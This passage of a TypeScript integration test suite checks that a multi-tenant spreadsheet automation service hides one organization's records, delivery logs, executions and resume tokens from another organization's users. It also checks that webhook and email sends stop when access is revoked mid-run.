        expect(plain(foreign, [a.sheet!, a.record!, btnField])).toEqual(plain(missing, [missingSheet, missingRecord, missingField]))
      }
      const { eventBus } = await import('../../src/integration/events/event-bus')
      const busUsers: string[][] = []
      const sub = eventBus.subscribe<{ userIds: string[]; message: string }>('automation.notification', p => {
        if (p.message === btnMsg) busUsers.push(p.userIds)
      })
      try {
        const ownBtn = await fx.call('aAdmin', 'POST', `/api/multitable/sheets/${a.sheet}/records/${a.record}/fields/${btnField}/button/run`, { body: { requestId: randomUUID() } })
        expect(ownBtn.status, ownBtn.text).toBe(200)
      } finally {
        eventBus.unsubscribe(sub)
      }
      const sentRows = await q('SELECT user_id FROM meta_record_subscription_notifications WHERE message = $1', [btnMsg])
      expect(sentRows.map(r => r.user_id)).toEqual([fx.users.aMember])
      expect(busUsers).toEqual([[fx.users.aMember]])
    } finally {
      await q('DELETE FROM meta_fields WHERE id = $1', [btnField])
    }
  })

  it('H5-ATK-3a & 3b: test-run sample records and DingTalk delivery logs hide the other organization', async () => {
    const a = fx.objects.a.ids
    const b = fx.objects.b.ids
    const ruleA = await plantRule({
      org: 'a',
      steps: [
        { type: 'send_dingtalk_person_message', config: { userIds: [fx.users.bMember, fx.users.aMember], titleTemplate: 'T', bodyTemplate: 'B' } },
      ],
    })
    for (const actor of ['aMember', 'aAdmin'] as const) {
      for (const mode of ['simulate', 'real_fire'] as const) {
        const missingRec = randomUUID()
        const body = (recordId: string) => ({
          mode, recordId,
          ...(mode === 'real_fire' ? { confirmSideEffects: true, testRunOperationId: randomUUID() } : {}),
        })
        const foreign = await fx.call(actor, 'POST', `/api/multitable/sheets/${a.sheet}/automations/${ruleA}/test`, { body: body(b.record!) })
        const missing = await fx.call(actor, 'POST', `/api/multitable/sheets/${a.sheet}/automations/${ruleA}/test`, { body: body(missingRec) })
        expect(foreign.status).toBe(404)
        expect(foreign.text).not.toContain(fx.objects.b.marker)
        expect(plain(foreign, [b.record!])).toEqual(plain(missing, [missingRec]))
      }
    }

    // 触发规则并在投递表中同时直插一条指向 B 群的投递记录，核对投递历史接口隐私边界。
    await service.handleEvent('multitable.record.created', {
      sheetId: a.sheet!, recordId: a.record!, data: {}, actorId: fx.users.aMember, _eventId: randomUUID(), _automationDepth: 0,
    })
    await q(
      `INSERT INTO dingtalk_group_deliveries (id, destination_id, source_type, subject, content, success, automation_rule_id, record_id)
       VALUES ($1, $2, 'automation', 's', 'c', true, $3, $4), ($5, $6, 'automation', 's', 'c', true, $3, $4)`,
      [randomUUID(), destinations.b, ruleA, a.record, randomUUID(), destinations.a],
    )
    const personLogs = await fx.call('aAdmin', 'GET', `/api/multitable/sheets/${a.sheet}/automations/${ruleA}/dingtalk-person-deliveries`)
    expect(personLogs.status, personLogs.text).toBe(200)
    const bRow = (personLogs.data?.data?.deliveries ?? []).find((d: any) => d.localUserId === fx.users.bMember)
    if (bRow) {
      expect(bRow.localUserExists).toBe(false)
      expect(bRow.localUserLabel).toBeUndefined()
      expect(bRow.localUserSubtitle).toBeUndefined()
      expect(bRow.localUserIsActive).toBeNull()
    }
    const groupLogs = await fx.call('aAdmin', 'GET', `/api/multitable/sheets/${a.sheet}/automations/${ruleA}/dingtalk-group-deliveries`)
    expect(groupLogs.status, groupLogs.text).toBe(200)
    expect((groupLogs.data?.data?.deliveries ?? []).map((d: any) => d.destinationId)).toEqual([destinations.a])

    for (const suffix of ['dingtalk-person-deliveries', 'dingtalk-group-deliveries'] as const) {
      const missingSheet = randomUUID()
      const missingRule = randomUUID()
      const foreign = await fx.call('bAdmin', 'GET', `/api/multitable/sheets/${a.sheet}/automations/${ruleA}/${suffix}`)
      const missing = await fx.call('bAdmin', 'GET', `/api/multitable/sheets/${missingSheet}/automations/${missingRule}/${suffix}`)
      expect(foreign.status).toBe(404)
      expect(plain(foreign, [a.sheet!, ruleA])).toEqual(plain(missing, [missingSheet, missingRule]))
    }
  })

  it('H5-ATK-3c: B1 webhook retry DNS wait and multi-recipient email stop on mid-flight revocation without resend', async () => {
    const ownerWh = await createOrgPerson('b')
    const whRule = await plantRule({
      org: 'b', owner: ownerWh,
      steps: [{ type: 'send_webhook', config: { url: 'https://hook.example.invalid/retry', method: 'POST' } }],
    })
    webhookStatuses = [500, 200]
    dnsHooks = [undefined, () => leaveOrg(ownerWh)]
    await service.handleEvent('multitable.record.created', {
      sheetId: fx.objects.b.ids.sheet!, recordId: fx.objects.b.ids.record!, data: {}, actorId: ownerWh, _eventId: randomUUID(), _automationDepth: 0,
    })
    const [whRun] = await runsOf(whRule)
    expect(whRun.status).toBe('failed')
    expect(whRun.error).toContain('RULE_MAY_NOT_SEND')
    expect(outboundWebhooks).toHaveLength(1)
    expect(whRun.steps[0].output).toMatchObject({ dispatched: true, attempts: 1 })

    vi.stubEnv('AUTOMATION_CLASSB_OUTBOUND_ENABLED', 'false')
    const ownerMail = await createOrgPerson('b')
    const recipients = ['r1@example.invalid', 'r2@example.invalid', 'r3@example.invalid']
    const mailRule = await plantRule({
      org: 'b', owner: ownerMail,
      steps: [{ type: 'send_email', config: { recipients, subjectTemplate: 'S', bodyTemplate: 'B' } }],
    })
    meanwhile = () => setOrgStatus('b', 'suspended')
    await service.handleEvent('multitable.record.created', {
      sheetId: fx.objects.b.ids.sheet!, recordId: fx.objects.b.ids.record!, data: {}, actorId: ownerMail, _eventId: randomUUID(), _automationDepth: 0,
    })
    const [mailRun] = await runsOf(mailRule)
    expect(mailRun.status).toBe('failed')
    expect(mailRun.error).toContain('email_partly_sent')
    expect(outboundEmails.map(m => m.to)).toEqual(['r1@example.invalid'])
    expect(mailRun.steps[0].output).toMatchObject({ reason: 'email_partly_sent', recipientCount: 3, acceptedCount: 1, unknownCount: 0 })

    await setOrgStatus('b', 'active')
    const retryRes = await fx.call('bAdmin', 'POST', `/api/multitable/automation-executions/${mailRun.id}/retry`, { body: { confirmSideEffects: true } })
    expect([retryRes.status, retryRes.code]).toEqual([409, 'RETRY_LEDGER_EVIDENCE_MISSING'])
    expect(outboundEmails.map(m => m.to)).toEqual(['r1@example.invalid'])
  })

  it('H5-ATK-3d: cross-org governance APIs and moved rules hide executions without consuming resume tokens', async () => {
    const a = fx.objects.a.ids
    const b = fx.objects.b.ids
    const failedRule = await plantRule({
      org: 'b', steps: [{ type: 'send_dingtalk_group_message', config: { destinationIds: [randomUUID()], titleTemplate: 'T', bodyTemplate: 'B' } }],
    })
    await service.handleEvent('multitable.record.created', {
      sheetId: b.sheet!, recordId: b.record!, data: {}, actorId: fx.users.bMember, _eventId: randomUUID(), _automationDepth: 0,
    })
    const [failedRun] = await runsOf(failedRule)

    const waitRule = await plantRule({
      org: 'b',
      steps: [
        { type: 'wait_for_callback', config: { reason: 'manual' } },
        { type: 'send_dingtalk_group_message', config: { destinationIds: [destinations.b], titleTemplate: 'T', bodyTemplate: 'B' } },
      ],
    })
    await service.handleEvent('multitable.record.created', {
      sheetId: b.sheet!, recordId: b.record!, data: {}, actorId: fx.users.bMember, _eventId: randomUUID(), _automationDepth: 0,
    })
    const [{ token }] = await q('SELECT resume_token AS token FROM multitable_automation_suspensions WHERE rule_id = $1', [waitRule])

    const listA = await fx.call('aAdmin', 'GET', `/api/multitable/automation-executions?sheetId=${b.sheet}&ruleId=${failedRule}`)
    expect(listA.status).toBe(200)
    expect(listA.data.executions).toEqual([])
    expect(listA.text).not.toContain(fx.objects.b.marker)

    const calls: Array<[ActorKey, string, string, object?]> = [
      ['aAdmin', 'GET', `/api/multitable/automation-executions/${failedRun.id}`],
      ['aAdmin', 'POST', `/api/multitable/automation-executions/${failedRun.id}/retry`, { confirmSideEffects: true }],
      ['aAdmin', 'POST', '/api/multitable/automation/resume', { resumeToken: token, confirmSideEffects: true }],
    ]
    for (const [idx, [actor, method, path, body]] of calls.entries()) {
      const unknown = randomUUID()
      const unknownPath = idx === 2 ? path : path.replace(failedRun.id, unknown)
      const unknownBody = idx === 2 ? { ...body, resumeToken: unknown } : body
      const foreign = await fx.call(actor, method, path, { body })
      const missing = await fx.call(actor, method, unknownPath, { body: unknownBody })
      expect(foreign.status).toBe(404)
      expect(plain(foreign, [idx === 2 ? token : failedRun.id])).toEqual(plain(missing, [unknown]))
    }
    expect((await q('SELECT status FROM multitable_automation_suspensions WHERE resume_token = $1', [token]))[0].status).toBe('pending')

    // 将规则 sheet_id 篡改移至 A，执行记录仍归属 B，此时两边管理员都不得读/重试/恢复。
    await q('UPDATE automation_rules SET sheet_id = $2 WHERE id = ANY($1::text[])', [[failedRule, waitRule], a.sheet])
    for (const actor of ['aAdmin', 'bAdmin'] as const) {
      const det = await fx.call(actor, 'GET', `/api/multitable/automation-executions/${failedRun.id}`)
      const ret = await fx.call(actor, 'POST', `/api/multitable/automation-executions/${failedRun.id}/retry`, { body: { confirmSideEffects: true } })
      const res = await fx.call(actor, 'POST', '/api/multitable/automation/resume', { body: { resumeToken: token, confirmSideEffects: true } })
      expect([det.status, ret.status, res.status]).toEqual([404, 404, 404])
    }
    // 移回 B 后，B 管理员仍可正常恢复未消耗的令牌。
    await q('UPDATE automation_rules SET sheet_id = $2 WHERE id = ANY($1::text[])', [[failedRule, waitRule], b.sheet])
    const resumed = await fx.call('bAdmin', 'POST', '/api/multitable/automation/resume', { body: { resumeToken: token, confirmSideEffects: true } })
    expect(resumed.status, resumed.text).toBe(200)
    expect(sentDingTalk).toEqual([destinations.b])
  })
})
